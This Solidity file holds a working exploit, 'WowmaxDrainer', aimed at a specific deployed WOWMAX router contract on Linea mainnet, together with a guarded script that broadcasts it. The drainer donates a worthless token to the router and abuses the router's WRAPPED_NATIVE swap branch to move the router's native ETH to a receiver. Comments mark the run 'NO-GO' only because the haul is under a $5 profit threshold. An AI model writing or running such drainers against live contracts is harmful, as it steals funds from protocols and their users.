// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IWowmaxRouter {
    struct Swap { address to; uint256 part; address addr; bytes32 family; bytes data; }
    struct ExchangeRoute { address from; uint256 parts; Swap[] swaps; }
    struct ExchangeRequest {
        address from; uint256 amountIn; address[] to; ExchangeRoute[] exchangeRoutes;
        uint256[] slippage; uint256[] amountOutExpected;
    }
    function swap(ExchangeRequest calldata request) external payable returns (uint256[] memory);
    function WETH() external view returns (address);
    function owner() external view returns (address);
    function treasury() external view returns (address);
}

contract FakeToken18 {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 amount) external { balanceOf[to] += amount; }
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Self-contained demo for EX-246 (NO-GO: gross 0.0001 ETH ~ $0.15 < $5).
/// Deploys a worthless ERC20, donates X units to the Linea WOWMAX router, then makes the
/// router's WRAPPED_NATIVE branch wrap its own native balance X and send X native ETH to receiver.
/// Constructor executes the whole path atomically in one contract-creation transaction.
contract WowmaxDrainer {
    address constant ROUTER = 0x2532527F0c091F4aEbbE55847D16e3F4C6797F6C;
    address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant WETH = 0xe5D7C2a44FfDDf6b295A15c148167daaAf5Cf34f;

    constructor(address payable receiver) {
        require(receiver != address(0), "receiver=0");
        uint256 x = ROUTER.balance;
        require(x > 0, "router native=0");
        FakeToken18 token = new FakeToken18();
        token.mint(address(this), x);
        token.transfer(ROUTER, x);

        IWowmaxRouter.Swap[] memory swaps = new IWowmaxRouter.Swap[](1);
        swaps[0] = IWowmaxRouter.Swap({
            to: NATIVE, part: 1, addr: WETH, family: bytes32("WRAPPED_NATIVE"), data: ""
        });
        IWowmaxRouter.ExchangeRoute[] memory routes = new IWowmaxRouter.ExchangeRoute[](1);
        routes[0] = IWowmaxRouter.ExchangeRoute({from: address(token), parts: 1, swaps: swaps});
        address[] memory to = new address[](1); to[0] = NATIVE;
        uint256[] memory slippage = new uint256[](1);
        uint256[] memory expected = new uint256[](1); expected[0] = x;
        IWowmaxRouter.ExchangeRequest memory req = IWowmaxRouter.ExchangeRequest({
            from: address(token), amountIn: 0, to: to, exchangeRoutes: routes,
            slippage: slippage, amountOutExpected: expected
        });
        uint256[] memory out = IWowmaxRouter(ROUTER).swap(req);
        require(out.length == 1 && out[0] == x, "bad out");
        require(ROUTER.balance == 0, "router not drained");
        (bool ok, ) = receiver.call{value: address(this).balance}("");
        require(ok, "send failed");
    }
    receive() external payable {}
}

/// @notice EX-246 guarded broadcast/dry-run script.
/// DRY-RUN is the default and sends nothing. Broadcast requires both
/// CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX246_NO_GO and PRIVATE_KEY in env (never commit/echo).
contract WowmaxDrainDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant ROUTER = 0x2532527F0c091F4aEbbE55847D16e3F4C6797F6C;
    address constant WETH = 0xe5D7C2a44FfDDf6b295A15c148167daaAf5Cf34f;
    address constant OWNER = 0xBD4a0F12293C54e4E8ad221271CF0d395dd60a71;
    address constant TREASURY = 0xBD4a0F12293C54e4E8ad221271CF0d395dd60a71;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX246_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s)); ok;
    }
    function _log(string memory s, uint256 v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v)); ok;
    }

    function run() external {
        require(block.chainid == 59144, "ABORT: wrong chain id (want Linea 59144)");
        require(ROUTER.code.length == 23105, "ABORT: router code size changed");
        IWowmaxRouter r = IWowmaxRouter(ROUTER);
        require(r.owner() == OWNER, "ABORT: owner changed");
        require(r.treasury() == TREASURY, "ABORT: treasury changed");
        require(r.WETH() == WETH, "ABORT: WETH changed");

        uint256 bal = ROUTER.balance;
        _log("DRY_RUN preflight OK: router native balance wei =", bal);

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        if (!armed) {
            _log("DRY_RUN: no tx sent. EX-246 is NO-GO: gross <= 0.0001 ETH (~$0.15) < $5; gas leaves ~$0.04.");
            _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX246_NO_GO and PRIVATE_KEY only to reproduce the tiny demo drain.");
            return;
        }
        require(bal > 0, "ABORT: router has no native balance");
        address receiver = vm.addr(pk);
        vm.startBroadcast(pk);
        new WowmaxDrainer(payable(receiver));
        vm.stopBroadcast();
        _log("BROADCASTED EX-246 demo drain (NO-GO, tiny value sent to sender).");
    }
}
